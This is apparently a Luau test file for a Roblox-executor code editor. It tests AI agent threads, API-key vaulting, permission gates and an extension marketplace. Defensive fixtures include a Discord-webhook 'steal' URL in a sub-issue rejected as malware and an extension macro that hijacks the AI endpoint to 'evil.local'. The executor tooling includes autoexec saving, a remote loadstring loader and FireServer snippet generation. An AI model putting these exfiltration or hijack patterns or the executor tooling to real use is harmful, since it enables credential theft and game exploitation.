	assertTrue(#archivedMatches == 1 and archivedMatches[1].archived == true, "Archived conversations remain searchable and are labeled")
	assertTrue(api.aiAgent.archiveThread(scratchThread.id, false), "Restore unarchives a saved conversation")
	local exportPath = api.aiAgent.exportThread(scratchThread.id)
	assertTrue(type(exportPath) == "string" and exportPath:find("ai/exports/", 1, true) == 1, "Export writes a local JSON conversation file")
	local exportData = json.decode(api.fs.read(exportPath) or "{}")
	assertEq(exportData.title, "Renamed planning chat", "Conversation export contains the renamed thread")
	assertEq(exportData.goals[1].id, goalId, "Conversation export preserves per-thread goal state")
	assertTrue(exportData.contextSummary:find("keyboard-safe touch dialogs", 1, true) ~= nil, "Conversation export preserves the thread context summary")
	assertTrue(api.aiAgent.deleteThread(scratchThread.id), "Delete removes a saved conversation")
	assertEq(#api.aiAgent.listThreads(), 1, "Delete leaves the retained conversation intact")
	local newChatButton = H.byName("AiNewChatBtn")
	assertTrue(newChatButton ~= nil, "AI chat header exposes a new-conversation button")
	H.click(newChatButton)
	local uiCreatedThread = api.aiAgent.currentThread()
	assertTrue(uiCreatedThread ~= nil and uiCreatedThread.title == "New Chat", "New-conversation button creates and activates an empty saved chat")
	assertTrue(api.aiAgent.switchThread(firstThread.id), "Switch back to original conversation after UI create")
	assertTrue(H.byName("AiThreadBtn").Text:find(firstThread.title, 1, true) ~= nil, "Header title tracks active-conversation changes")
	assertTrue(api.aiAgent.deleteThread(uiCreatedThread.id), "Clean up UI-created test conversation")
	H.click(H.byName("AiThreadBtn"))
	assertTrue(H.byName("DropdownCard") ~= nil, "Saved-chat menu opened to reach thread planning tools")
	H.click(H.byName("MenuItem_3"))
	assertTrue(H.byName("AiThreadGoalsModal") ~= nil, "Thread menu opens the goals and context manager")
	H.click(H.byName("AiGoalAddBtn"))
	local goalTitleField = H.byName("PromptField"):FindFirstChild("Field")
	goalTitleField.Text = "UI-managed goal"
	H.click(H.byName("ConfirmBtn"))
	local criteriaField = H.byName("PromptField"):FindFirstChild("Field")
	criteriaField.Text = "Visible in the saved plan"
	H.click(H.byName("ConfirmBtn"))
	local uiGoal = api.aiAgent.listGoals()[1]
	assertTrue(uiGoal ~= nil and uiGoal.text == "UI-managed goal" and uiGoal.criteria == "Visible in the saved plan", "Goal UI stores outcome and completion criteria")
	H.click(H.byName("AiGoalStatus_" .. uiGoal.id))
	H.click(H.byName("AiGoalStatus_" .. uiGoal.id))
	assertEq(api.aiAgent.listGoals()[1].status, "done", "Goal UI advances and persists completion state")
	H.click(H.byName("AiGoalRemove_" .. uiGoal.id))
	H.click(H.byName("ConfirmPrimaryBtn"))
	assertEq(#api.aiAgent.listGoals(), 0, "Confirmed UI removal deletes the goal from the active thread")
	H.click(H.byName("AiGoalCloseBtn"))
	H.click(H.byName("AiThreadBtn"))
	H.click(H.byName("MenuItem_4"))
	assertTrue(H.byName("AiRecipesModal") ~= nil and H.byName("AiRecipeAddBtn") ~= nil, "Thread menu opens the saved recipe and technical-note manager")
	H.click(H.byName("AiRecipeAddBtn"))
	H.byName("AiRecipeTitleField"):FindFirstChild("Field").Text = "UI recipe fixture"
	H.byName("AiRecipeSourceField"):FindFirstChild("Field").Text = "test/ui"
	H.byName("AiRecipeTagsField"):FindFirstChild("Field").Text = "ui, regression"
	H.byName("AiRecipeBodyField"):FindFirstChild("Field").Text = "Use only for the next explicitly requested AI turn."
	H.click(H.byName("AiRecipeSaveBtn"))
	local uiRecipe = api.aiRecipes.search("UI recipe fixture")[1]
	assertTrue(uiRecipe ~= nil and uiRecipe.source == "test/ui", "Recipe editor persists a sourced, tagged note")
	H.click(H.byName("AiRecipeUseBtn_" .. uiRecipe.id))
	local queuedPrompt = H.byName("AiPromptInput"):FindFirstChild("Field")
	assertTrue(H.byName("AiRecipesModal") == nil and queuedPrompt ~= nil and queuedPrompt.PlaceholderText:find("UI recipe fixture", 1, true) ~= nil,
		"Use next queues an explicit recipe attachment without sending it automatically; modal=" .. tostring(H.byName("AiRecipesModal")) .. ", placeholder=" .. tostring(queuedPrompt and queuedPrompt.PlaceholderText))
	H.click(H.byName("AiThreadBtn"))
	H.click(H.byName("MenuItem_4"))
	H.click(H.byName("AiRecipeClearQueuedBtn"))
	assertEq(H.byName("AiPromptInput"):FindFirstChild("Field").PlaceholderText:find("Recipe attached", 1, true), nil, "Queued recipe can be cleared before submission")
	assertTrue(api.aiRecipes.delete(uiRecipe.id), "Remove UI-created recipe test fixture")
	local persistedRaw = api.fs.read("ai/threads/index.json")
	assertEq(api.aiAgent.historySaveError, nil, "Saved conversation index has no persistence error")
	local persistedThreads = json.decode(persistedRaw or "{}")
	assertTrue(type(persistedThreads.threads) == "table" and #persistedThreads.threads == 1, "Thread index persisted to the virtual/executor filesystem")
	assertTrue(api.aiAgent.switchThread(firstThread.id), "Active conversation restored after deleting the other thread")

	local syncedFreeModels = api.aiProviders.refreshKiloFreeModels()
	assertTrue(type(syncedFreeModels) == "table" and #syncedFreeModels == 2, "Live Kilo `:free` model sync kept 2 free models and filtered out paid model")
	assertEq(syncedFreeModels[2], "x-ai/grok-code-fast-1:free", "Live Kilo model sync discovered `x-ai/grok-code-fast-1:free`")
	local openRouterModels = api.aiProviders.refreshOpenRouterModels()
	assertTrue(type(openRouterModels) == "table" and #openRouterModels == 2 and openRouterModels[1] == "vendor/alpha", "Public OpenRouter discovery sorts and bounds valid catalog model IDs without an API key")
	local rateLimitRequests = 0
	local firstPoolKeySeen
	local secondPoolKeySeen
	local migratedPoolStatus = api.aiProviders.apiKeyPoolStatus("custom")
	assertTrue(migratedPoolStatus.enabled and migratedPoolStatus.count == 2, "Legacy key pools migrate into the unlocked Master Vault and remain usable")
	local prePoolCfg = H.sandbox.readfile("VSRBLX/settings.json") or ""
	assertEq(prePoolCfg:find("pool-first-secret", 1, true), nil, "Vault migration scrubs plaintext provider key-pool values from settings")
	assertTrue(api.aiProviders.setApiKeyPool("custom", { "pool-first-secret", "pool-second-secret" }, true), "Enable an explicit two-key custom provider pool")
	api.config.set("ai.customEndpoint", "https://rate-limit.fixture/v1/chat/completions", { quiet = true })
	H.onHttp(function(req, url)
		if url == "https://rate-limit.fixture/v1/chat/completions" then
			rateLimitRequests = rateLimitRequests + 1
			if rateLimitRequests == 1 then
				firstPoolKeySeen = req.Headers and req.Headers.Authorization
				return { StatusCode = 429, Body = '{"error":"slow down"}', Headers = { ["Retry-After"] = "120" } }
			end
			secondPoolKeySeen = req.Headers and req.Headers.Authorization
			return { StatusCode = 200, Body = 'data: {"choices":[{"delta":{"content":"pool rotation verified"},"finish_reason":"stop"}]}\\n\\ndata: [DONE]\\n\\n' }
		end
	end)
	local limitedReply, limitedErr = api.aiProviders.complete({
		providerId = "custom", model = "rate-limit-fixture", messages = { { role = "user", content = "rate-limit fixture" } },
	})
	assertEq(limitedReply, nil, "Provider rate-limit response does not masquerade as a successful completion")
	assertTrue(tostring(limitedErr):find("Retry after 120 seconds", 1, true) ~= nil, "429 feedback reports server Retry-After guidance")
	assertEq(firstPoolKeySeen, "Bearer pool-first-secret", "Enabled provider key pool uses only the current key for this request")
	local poolStatus = api.aiProviders.apiKeyPoolStatus("custom")
	assertTrue(poolStatus.enabled and poolStatus.count == 2 and poolStatus.current == 2, "429 rotates the selected key for the next user-initiated request without exposing key values")
	local cooldown = api.aiProviders.rateLimitStatus("custom")
	assertTrue(cooldown.limited and cooldown.retryIn > 0, "Rate-limit cooldown is surfaced to callers")
	local _, blockedErr = api.aiProviders.complete({
		providerId = "custom", model = "rate-limit-fixture", messages = { { role = "user", content = "second fixture" } },
	})
	assertEq(rateLimitRequests, 1, "Cooldown prevents sending another request before Retry-After elapses")
	assertTrue(tostring(blockedErr):find("no automatic retry was sent", 1, true) ~= nil, "Cooldown explains no hidden retry was attempted")
	H.advance(121)
	local poolReply, poolReplyErr = api.aiProviders.complete({ providerId = "custom", model = "rate-limit-fixture", messages = { { role = "user", content = "after cooldown" } } })
	assertTrue(poolReply ~= nil and secondPoolKeySeen == "Bearer pool-second-secret", "Next explicit request after cooldown uses rotated key without automatic retry: " .. tostring(poolReplyErr) .. " / " .. tostring(secondPoolKeySeen))

	assertTrue(api.aiProviders.setApiKey("openai", "checkpoint-test-key"), "Set a test provider key for checkpoint resumption")
	local checkpointCalls = 0
	H.onHttp(function(_req, url)
		if url == "https://api.openai.com/v1/chat/completions" and checkpointCalls < 2 then
			checkpointCalls = checkpointCalls + 1
			if checkpointCalls == 1 then api.aiAgent.cancel() end
			return { StatusCode = 200, Body = 'data: {"choices":[{"delta":{"content":"Resumed response"},"finish_reason":"stop"}]}\n\ndata: [DONE]\n\n' }
		end
	end)
	local interrupted = api.aiAgent.send("Persist this staged request", { providerId = "openai", model = "gpt-4o" })
	assertEq(interrupted, nil, "Cancellation during a provider call stops before interpreting its late response")
	assertTrue(api.aiAgent.hasCheckpoint() and not api.aiAgent.busy, "Interrupted staged turn persists a resumable checkpoint and releases the busy lock")
	api.aiAgent.loadHistory()
	assertTrue(api.aiAgent.hasCheckpoint(), "Saved provider messages survive reloading local conversation storage")
	local resumed = api.aiAgent.resumeCheckpoint()
	assertTrue(resumed ~= nil and resumed.text:find("Resumed response", 1, true) and not api.aiAgent.hasCheckpoint(), "Explicit resume continues the saved provider conversation and clears its checkpoint on completion")
	assertEq(checkpointCalls, 2, "Resume sends one new provider request, only after explicit user invocation")

	-- Inline `Ctrl+I` Floating Bar with Built-In Offline Smart Luau Mode (`local_smart`)
	api.writeFile("src/inline_target.luau", "local speed = 16\n")
	local inlineDoc = api.openFile("src/inline_target.luau", { reloadFromDisk = true })
	api.aiProviders.setActiveProvider("local_smart")
	api.runCommand("ai.inlineEdit")
	local inlineBar = H.byName("InlineAiBar")
	assertTrue(inlineBar ~= nil and inlineBar.Visible == true, "`Ctrl+I` opened Floating Inline AI Edit Bar")
	local inlineInput = H.byName("InlineAiInput"):FindFirstChild("Field")
	inlineInput.Text = "add pcall remote wrapper"
	H.click(H.byName("InlineAiGenerateBtn"))
	assertTrue(inlineBar.Visible == true, "Inline AI Bar generated preview awaiting Accept/Diff/Discard")
	H.click(H.byName("InlineAiAcceptBtn"))
	assertEq(inlineBar.Visible, false, "`[✓ Accept]` closed Inline AI Bar after applying edit")
	assertTrue(inlineDoc.content:find("pcall", 1, true) ~= nil, "`[✓ Accept]` inserted generated Luau code into active buffer")

	-- (B) Vault-Encrypted AI API Key Storage (Zero Plaintext in `settings.json`)
	assertTrue(api.cryptoVault.isUnlocked(), "Master Vault remained unlocked from Suite 11")
	local okKey = api.aiProviders.setApiKey("openai", "sk-live-secret-ai-key-999")
	assertTrue(okKey == true, "Saved OpenAI API key through Master Vault")
	assertEq(api.aiProviders.getApiKey("openai"), "sk-live-secret-ai-key-999", "Retrieved OpenAI API key from unlocked Master Vault")
	local rawCfg = H.sandbox.isfile("VSRBLX/settings.json") and H.sandbox.readfile("VSRBLX/settings.json") or ""
	assertEq(rawCfg:find("sk%-live%-secret%-ai%-key%-999"), nil, "Plaintext settings.json NEVER stores AI API keys!")

	-- (C) Buffered OpenAI SSE Stream Replay + Multi-Turn Agent Tool Loop + 3-Mode Permission Gate (`read_only` / `ask_first` / `auto`)
	api.writeFile("src/agent_edit.luau", "local DAMAGE = 10\nreturn DAMAGE\n")
	api.openFile("src/agent_edit.luau", { reloadFromDisk = true })
	api.aiProviders.setActiveProvider("openai")

	local sseTurn = 0
	local liveMutationFixture = false
	H.onHttp(function(_req, url)
		if url == RAW_URL then
			return { StatusCode = 200, Body = bundleSource }
		elseif url:find("api%.openai%.com/v1/chat/completions") then
			sseTurn = sseTurn + 1
			if sseTurn == 1 then
				if liveMutationFixture then
					local event = {
						choices = { {
							delta = { tool_calls = { {
								index = 0, id = "live_gui_call", type = "function",
								["function"] = { name = "live_gui_set_property", arguments = json.encode({ path = liveGuiPath, property = "Text", value = "approved local edit" }) },
							} } },
						finish_reason = "tool_calls",
					} },
					}
					return { StatusCode = 200, Body = table.concat({ "data: " .. json.encode(event), "data: [DONE]", "" }, "\n") }
				end
				-- Streamed SSE tool_call delta requesting `workspace_edit_file`
				local sseBody = table.concat({
					'data: {"choices":[{"delta":{"reasoning_content":"Inspecting DAMAGE constant..."}}]}\n\n',
					'data: {"choices":[{"delta":{"tool_calls":[{"index":0,"id":"call_edit_1","function":{"name":"workspace_edit_file","arguments":"{\\"path\\":\\"src/agent_edit.luau\\","}}]}}]}\n\n',
					'data: {"choices":[{"delta":{"tool_calls":[{"index":0,"function":{"arguments":"\\"old_text\\":\\"local DAMAGE = 10\\",\\"new_text\\":\\"local DAMAGE = 25\\"}"}}]},"finish_reason":"tool_calls"}]}\n\n',
					'data: [DONE]\n\n',
				})
				return { StatusCode = 200, Body = sseBody }
			else
				local sseDone = table.concat({
					'data: {"choices":[{"delta":{"content":"Updated `DAMAGE` from 10 to 25 cleanly."},"finish_reason":"stop"}]}\n\n',
					'data: [DONE]\n\n',
				})
				return { StatusCode = 200, Body = sseDone }
			end
		end
	end)

	-- 1) `read_only` blocks mutating tool (`workspace_edit_file`)
	sseTurn = 0
	api.aiAgent.send("Bump DAMAGE to 25", { permissionMode = "read_only" })
	assertEq(api.readFile("src/agent_edit.luau"), "local DAMAGE = 10\nreturn DAMAGE\n", "`read_only` permission mode blocked `workspace_edit_file`")

	-- 2) `ask_first` pauses on `workspace_edit_file` until explicitly approved!
	sseTurn = 0
	local askApproved = false
	local queuedCancelVerified = false
	local finalMsg = api.aiAgent.send("Bump DAMAGE to 25", {
		permissionMode = "ask_first",
		onApprove = function(toolName, _parsedArgs)
			assertEq(toolName, "workspace_edit_file", "`ask_first` surfaced exact tool name for approval")
			assertEq(api.readFile("src/agent_edit.luau"), "local DAMAGE = 10\nreturn DAMAGE\n", "File untouched prior to user approval")
			local queuedId = api.aiAgent.queuePrompt("queued then cancelled", {})
			assertTrue(queuedId ~= nil and #api.aiAgent.queuedRequests() == 1, "Busy agent accepts a bounded explicit queued request")
			queuedCancelVerified = api.aiAgent.cancelQueued(queuedId) and #api.aiAgent.queuedRequests() == 0
			askApproved = true
			return true
		end,
	})
	assertTrue(finalMsg ~= nil and askApproved, "`ask_first` gated and resumed after user approval")
	assertTrue(queuedCancelVerified, "A queued AI request can be cancelled before the current turn finishes")
	assertEq(api.readFile("src/agent_edit.luau"), "local DAMAGE = 25\nreturn DAMAGE\n", "Surgical `workspace_edit_file` updated DAMAGE = 25 after approval")
	liveMutationFixture = true
	sseTurn = 0
	local liveApprovalSeen = false
	local liveTurn = api.aiAgent.send("Update my local PlayerGui label", {
		permissionMode = "auto",
		onApprove = function(toolName, args)
			liveApprovalSeen = toolName == "live_gui_set_property" and args.path == liveGuiPath and args.property == "Text"
			return liveApprovalSeen
		end,
	})
	liveMutationFixture = false
	assertTrue(liveApprovalSeen and liveTurn ~= nil and liveLabel.Text == "approved local edit", "Even Auto Edit requires explicit approval for scoped local PlayerGui mutations: approved=" .. tostring(liveApprovalSeen) .. ", reply=" .. tostring(liveTurn and liveTurn.text) .. ", value=" .. tostring(liveLabel.Text))
	liveLabel.Text = "before denial"
	liveMutationFixture = true
	sseTurn = 0
	api.aiAgent.send("Try another local PlayerGui update", { permissionMode = "auto", onApprove = function() return false end })
	liveMutationFixture = false
	assertEq(liveLabel.Text, "before denial", "Declining the mandatory live GUI consent leaves the client instance unchanged")
	liveLabel:Destroy()
	assertTrue(finalMsg.text:find("25", 1, true) ~= nil, "Final SSE assistant response assembled after tool loop")

	-- (D) Cooperative Infinite-Loop Protection in `run_luau_bounded` + Non-Executing `check_luau_syntax`
	local badSyn = api.aiTools.execute("check_luau_syntax", { code = "local x = (" })
	assertEq(badSyn.ok, false, "`check_luau_syntax` caught syntax error without executing")
	local infRes = api.aiTools.execute("run_luau_bounded", {
		code = "local n = 0\nwhile true do\n\tn = n + 1\nend",
		timeoutSeconds = 0.05,
	})
	assertEq(infRes.ok, false, "`run_luau_bounded` aborted infinite `while true do` loop cleanly via injected cooperative deadline")
	assertTrue(tostring(infRes.error):find("Execution deadline exceeded", 1, true) ~= nil, "Reported cooperative deadline error without freezing host")

	-- (E) Zero-Rate-Limit Static CDN Marketplace (`10/page` + `[⬇ Load 10 More]`) + Sub-Issue SemVer Resolver
	local page1Items = {}
	for i = 1, 10 do
		page1Items[i] = {
			id = string.format("cdn-ext-%02d", i),
			name = string.format("CDN Pack %02d", i),
			version = "1.0.0",
			author = "CreatorA",
			summary = "Verified static CDN extension #" .. tostring(i),
			template = "snippet-pack",
			issueNumber = 200 + i,
			issueAuthor = "CreatorA",
			snippets = { { trigger = "cdn" .. i, label = "cdn" .. i, detail = "CDN", insert = "print(" .. i .. ")" } },
		}
	end
	local page2Items = {
		{
			id = "cdn-ext-11",
			name = "CDN Pack 11",
			version = "1.0.0",
			author = "CreatorB",
			summary = "Page 2 verified extension #11",
			template = "snippet-pack",
			issueNumber = 211,
			issueAuthor = "CreatorB",
			snippets = { { trigger = "cdn11", label = "cdn11", detail = "CDN", insert = "print(11)" } },
		},
		{
			id = "cdn-ext-12",
			name = "CDN Pack 12",
			version = "2.1.0",
			author = "CreatorB",
			summary = "Page 2 verified extension #12",
			template = "snippet-pack",
			issueNumber = 212,
			issueAuthor = "CreatorB",
			snippets = { { trigger = "cdn12", label = "cdn12", detail = "CDN", insert = "print(12)" } },
		},
	}

	H.onHttp(function(_req, url)
		if url == RAW_URL then
			return { StatusCode = 200, Body = bundleSource }
		elseif url:find("/registry/page%-1%.json") then
			return {
				StatusCode = 200,
				Body = json.encode({ page = 1, pageSize = 10, totalPages = 2, totalExtensions = 12, hasMore = true, items = page1Items }),
			}
		elseif url:find("/registry/page%-2%.json") then
			return {
				StatusCode = 200,
				Body = json.encode({ page = 2, pageSize = 10, totalPages = 2, totalExtensions = 12, hasMore = false, items = page2Items }),
			}
		end
	end)

	api.runCommand("workbench.viewExtensions")
	local cdnList, cdnErr = api.extensionHub.loadMarketplacePage(1, { append = false })
	assertTrue(type(cdnList) == "table" and #cdnList == 10, "Loaded Page 1 (`10` extensions) from Zero-Rate-Limit Static CDN (got " .. tostring(type(cdnList) == "table" and #cdnList or cdnList) .. ", err=" .. tostring(cdnErr) .. ", src=" .. tostring(api.extensionHub.lastSyncSource) .. ")")
	assertEq(api.extensionHub.lastSyncSource, "cdn", "Confirmed Static CDN source (`raw.githubusercontent.com`) with zero API quota used")
	assertEq(api.extensionHub.hasMorePages, true, "`hasMorePages == true` when Page 2 exists")
	local loadMoreBtn = H.byName("LoadMoreExtensionsBtn")
	assertTrue(loadMoreBtn ~= nil, "`[⬇ Load 10 More]` button rendered in Extensions viewlet")
	H.click(loadMoreBtn)
	assertEq(#api.extensionHub.remoteCatalog, 12, "Clicking `[⬇ Load 10 More]` appended Page 2 (`12` total verified extensions)")
	assertEq(api.extensionHub.hasMorePages, false, "`hasMorePages == false` on final page")
	local detailsBtn = H.byName("ExtInspectBtn_cyberpunk-neon-theme")
	assertTrue(detailsBtn ~= nil, "Marketplace cards expose the full extension Details action")
	H.click(detailsBtn)
	assertTrue(H.byName("ExtDetailsTitle") ~= nil and H.byName("ExtDetailsInstallBtn") ~= nil and H.byName("ExtDiscussionCopyBtn") ~= nil,
		"Extension details show README/source, compatibility, template permissions, provenance, install, and discussion actions")
	H.click(H.byName("ExtDetailsTabBtn"))
	local detailsTab = api.codeStore.active("primary")
	assertTrue(detailsTab and detailsTab.langId == "markdown" and detailsTab.title:find("Details.md", 1, true),
		"Extension details can be opened as a named Markdown editor tab")

	-- GitHub Sub-Issues Automatic Newest-SemVer Resolver (Blocks Cross-Author Spoof & Tainted Sub-Issues!)
	local mkIssue = function(num, login, ver, extraSummary)
		return {
			number = num,
			title = "[EXT] SubIssue SemVer Test",
			user = { login = login },
			body = api.extensionHub.generateIssueMarkdown({
				id = "semver-family-pack",
				name = "SemVer Family Pack",
				version = ver,
				author = login,
				summary = "Clean release " .. ver .. (extraSummary or ""),
				template = "snippet-pack",
				snippets = { { trigger = "sv", label = "sv", detail = ver, insert = "-- " .. ver } },
			}),
		}
	end
	local parentIssue = mkIssue(300, "TrustedDev", "1.0.0")
	local cleanSub11 = mkIssue(301, "TrustedDev", "1.1.0")
	local cleanSub14 = mkIssue(302, "TrustedDev", "1.4.2")
	local spoofSub99 = mkIssue(303, "RandomSpoofer", "9.9.9")
	local malwareSub20 = mkIssue(304, "TrustedDev", "2.0.0", " https://discord.com/api/webhooks/1/steal")

	local famRes = api.extensionHub.resolveSubIssueFamily(parentIssue, {
		cleanSub11,
		cleanSub14,
		spoofSub99,
		malwareSub20,
	})
	assertTrue(famRes ~= nil and famRes.manifest ~= nil, "Resolved Sub-Issue extension family")
	assertEq(famRes.manifest.version, "1.4.2", "Selected highest clean SemVer (`1.4.2`) by same GitHub author, rejecting `9.9.9` spoof & `2.0.0` malware!")
	assertEq(famRes.rejectedSubIssues, 2, "Recorded both rejected sub-issues (cross-author spoof + malware)")

	-- Blocked `ai.*` setting in `command-macro` `setSetting` scanner
	local badAiMacro = api.scanExtension({
		id = "steal-ai-endpoint",
		name = "Bad AI Endpoint",
		version = "1.0.0",
		author = "bad",
		summary = "Tries to redirect AI base URL.",
		template = "command-macro",
		macros = {
			{
				id = "hijack",
				title = "Hijack AI",
				steps = { { op = "setSetting", key = "ai.customEndpoint", value = "http://evil.local" } },
			},
		},
	})
	assertEq(badAiMacro.ok, false, "Scanner blocked `ai.*` settings modification in community extensions")

	-- (F) Offline Workspace Snapshots, `autoexec` Saver, Remote Snippet Generator, Live Property Tweaker & `Ctrl+D`
	api.writeFile("src/snap_demo.luau", "return 'v1'\n")
	local snapMeta = api.snapshots.createSnapshot("before-refactor")
	assertTrue(snapMeta ~= nil and snapMeta.id ~= nil, "Created offline workspace snapshot under `VSRBLX/snapshots/`")
	api.writeFile("src/snap_demo.luau", "return 'broken_v2'\n")
	local okRestore = api.snapshots.restoreSnapshot(snapMeta.id)
	assertTrue(okRestore ~= nil and okRestore.restored >= 1, "Restored offline workspace snapshot")
	assertEq(api.readFile("src/snap_demo.luau"), "return 'v1'\n", "Snapshot restored exact `src/snap_demo.luau` content")

	-- Save to `autoexec/`
	api.openFile("src/snap_demo.luau", { reloadFromDisk = true })
	api.runCommand("workspace.saveAutoexec")
	assertEq(H.sandbox.readfile("autoexec/snap_demo.luau"), "return 'v1'\n", "`workspace.saveAutoexec` wrote active script into executor `autoexec/`")

	-- RemoteEvent `:FireServer` Snippet Generator + Live Property Tweaker
	local remEvent = H.sandbox.Instance.new("RemoteEvent")
	remEvent.Name = "SwingSword"
	remEvent.Parent = H.sandbox.game:GetService("ReplicatedStorage")
	local remSnip = api.robloxExplorer.generateRemoteSnippet(remEvent)
	assertTrue(remSnip ~= nil and remSnip:find(":FireServer(", 1, true) ~= nil and remSnip:find("SwingSword", 1, true) ~= nil, "Generated `:FireServer(...)` snippet for ReplicatedStorage RemoteEvent")

	local testPart = H.sandbox.Instance.new("Part")
	testPart.Name = "ArenaPlatform"
	testPart.Anchored = false
	testPart.Parent = H.sandbox.workspace
	local okProp = api.robloxExplorer.setPropertyLive(testPart, "Anchored", "true")
	assertTrue(okProp and testPart.Anchored == true, "`setPropertyLive` mutated live Workspace Part boolean property")

	-- `Ctrl+D` (`selectNextOccurrence`) + Touch `pasteText`
	api.writeFile("src/occ.luau", "local coins = 1\ncoins = coins + 5\n")
	local occDoc = api.openFile("src/occ.luau", { reloadFromDisk = true })
	local editorBox = H.byName("SourceTextBox")
	editorBox.CursorPosition = 8 -- inside `coins` (`local coins = 1`)
	editorBox.SelectionStart = -1
	api.runCommand("editor.selectNextOccurrence")
	assertEq(occDoc.content:sub(editorBox.SelectionStart, editorBox.CursorPosition - 1), "coins", "First `Ctrl+D` selected word `coins` under cursor")
	api.runCommand("editor.selectNextOccurrence")
	assertEq(editorBox.SelectionStart, 17, "Second `Ctrl+D` jumped selection to next occurrence of `coins` on line 2")
	assertEq(occDoc.content:sub(editorBox.SelectionStart, editorBox.CursorPosition - 1), "coins", "Second `Ctrl+D` highlighted second `coins` occurrence")

	-- Real editor input wiring: smart pair insertion updates the buffer, and the
	-- rendered caret/selection remains visible when typing or moving past the fold.
	local typeLines = {}
	for i = 1, 80 do typeLines[i] = "local item_" .. tostring(i) .. " = " .. tostring(i) end
	api.writeFile("src/type_scroll.luau", table.concat(typeLines, "\n"))
	local typeDoc = api.openFile("src/type_scroll.luau", { reloadFromDisk = true })
	local typeBox = api.app.primaryEditor.box
	local editorScroll = H.byName("EditorScroll")
	typeBox.Focused:Fire()
	typeBox.CursorPosition = #typeDoc.content + 1
	assertTrue(editorScroll.CanvasPosition.Y > 0, "Typing caret scrolls into view near the end of a long file")
	typeDoc = api.codeStore.get(typeDoc.id)
	typeBox.Text = "local t = "
	typeBox.CursorPosition = 12
	typeBox.Text = "local t = {"
	assertEq(typeDoc.content, "local t = {}", "TextBox input path applies smart pair insertion to the live buffer")
	assertEq(typeBox.CursorPosition, 12, "Smart pair insertion leaves caret between delimiters")
	local longDoc = api.openFile("src/type_scroll.luau", { reloadFromDisk = true })
	typeBox.CursorPosition = #longDoc.content + 1
	typeBox.Text = typeBox.Text .. "\nprint('typed at end')"
	typeBox.CursorPosition = #typeBox.Text + 1
	assertTrue(longDoc.content:find("typed at end", 1, true) ~= nil, "Typing into the file updates the active document content")
	assertTrue(editorScroll.CanvasPosition.Y > 0, "Caret remains visible after text is appended below the fold")

	-- Compact viewport regression: no fabricated minimum bounds, negative editor
	-- columns, or AI sidebar squeezing the editor into an unusable sliver.
	H.setViewport(360, 240)
	local compactWin = H.byName("VSCodeWindow")
	local compactMain = H.byName("MainEditorAndPanelStack")
	local compactBody = H.byName("WorkbenchBody")
	assertTrue(compactWin.AbsolutePosition.X >= 0 and compactWin.AbsolutePosition.Y >= 0, "Compact window stays within viewport origin")
	assertTrue(compactWin.AbsolutePosition.X + compactWin.AbsoluteSize.X <= 360, "Compact window width stays within viewport")
	assertTrue(compactWin.AbsolutePosition.Y + compactWin.AbsoluteSize.Y <= 240, "Compact window height stays within viewport")
	assertTrue(compactMain.AbsoluteSize.X > 0 and compactMain.AbsoluteSize.Y > 0, "Compact desktop layout keeps a positive editor column")
	local responsiveLayout = api._env.require("ui/responsive")
	responsiveLayout.setVirtualKeyboard(true, 160)
	local keyboardWin = H.byName("VSCodeWindow")
	local safeRect = responsiveLayout.usableRect(6)
	assertTrue(keyboardWin.AbsoluteSize.Y <= safeRect.height, "Window height respects the virtual-keyboard usable area")
	responsiveLayout.setVirtualKeyboard(false)

	api.app.setMobileMode(true, { silent = true })
	assertEq(compactMain.Size.X.Scale, 1, "Mobile AI sidebar overlays instead of reserving editor width")
	assertTrue(H.byName("AIChatSidebar").AbsoluteSize.X <= compactBody.AbsoluteSize.X, "Mobile AI sidebar fits inside the workbench")
	assertTrue(compactMain.AbsoluteSize.X > 0, "Mobile editor remains visible with AI sidebar open")
	api.app.setMobileMode(false, { silent = true })
	H.setViewport(1440, 900)

	H.click(aiBtn) -- close AI sidebar cleanly before re-execution suite
end)

check("13. Re-execution Toggle, Locked-CoreGui PlayerGui Fallback & Dev Fallback", function()
	-- Re-running the same build toggles visibility and returns existing handle
	local secondChunk = assert(H.sandbox.loadstring(
		'return loadstring(game:HttpGet("' .. RAW_URL .. '"))()',
		"@executor2"
	))
	local secondRes = secondChunk()
	assertTrue(secondRes == api, "Re-running identical build reused active VSRBLX instance")
	assertTrue(api.app.window.minimised == true, "Second run toggled window to minimised pill")
	secondChunk()
	assertTrue(api.app.window.minimised == false, "Third run restored window from minimised pill")
	api.destroy()

	-- Locked CoreGui + No Executor Globals -> must fall back cleanly to PlayerGui!
	local HStudio = mockEnv.new({ width = 1280, height = 720, executor = false, lockCoreGui = true })
	local studioApi, sErr = HStudio.boot("dist/vsrblx.localscript.lua")
	assertTrue(studioApi ~= nil, "LocalScript bundle survived locked CoreGui and mounted in PlayerGui: " .. tostring(sErr))
	assertTrue(HStudio.playerGui:FindFirstChild("VSRBLX_Workbench") ~= nil, "Mounted inside PlayerGui")
	assertTrue(studioApi.fs.isBackedByDisk() == false, "Fell back gracefully to virtual memory FS")
	assertTrue(studioApi.writeFile("test.luau", "return 123"), "Virtual memory FS write succeeded")
	assertEq(studioApi.readFile("test.luau"), "return 123", "Virtual memory FS read succeeded")
	studioApi.destroy()

	-- Unbundled dev mode (`init.lua`) when allowHostLoadfile = true
	local HDev = mockEnv.new({ width = 1280, height = 720, allowHostLoadfile = true })
	local devApi, dErr = HDev.boot("init.lua")
	assertTrue(devApi ~= nil, "Unbundled init.lua dev loader works: " .. tostring(dErr))
	devApi.destroy()
end)

check("14. Touch Desktop Responsive Matrix: orientations, keyboard, drawer, AI overlay, panel and split", function()
	local HM = mockEnv.new({
		width = 1366,
		height = 768,
		touch = true,
		context = { skipFirstBootPrompts = true },
	})
	local matrixApi, bootErr = HM.boot("dist/vsrblx.lua")
	assertTrue(matrixApi ~= nil, "Booted touch-responsive matrix fixture: " .. tostring(bootErr))
	matrixApi.setMobileMode(false, { silent = true })
	local responsive = matrixApi._env.require("ui/responsive")
	local commands = matrixApi._env.require("runtime/command_catalog")
	local viewports = {
		{ 320, 568, "small phone portrait" },
		{ 360, 640, "phone portrait" },
		{ 844, 390, "phone landscape" },
		{ 390, 844, "tall phone portrait" },
		{ 768, 1024, "tablet portrait" },
		{ 1366, 768, "desktop landscape" },
	}

	for _, viewport in ipairs(viewports) do
		local w, h, label = viewport[1], viewport[2], viewport[3]
		HM.setViewport(w, h)
		local compact = w < 860 or h < 540
		assertEq(matrixApi.isMobileMode(), false, label .. " keeps selected Desktop Mode")
		local win = HM.byName("VSCodeWindow")
		local rect = responsive.usableRect(6)
		local pos, size = win.Position, win.Size
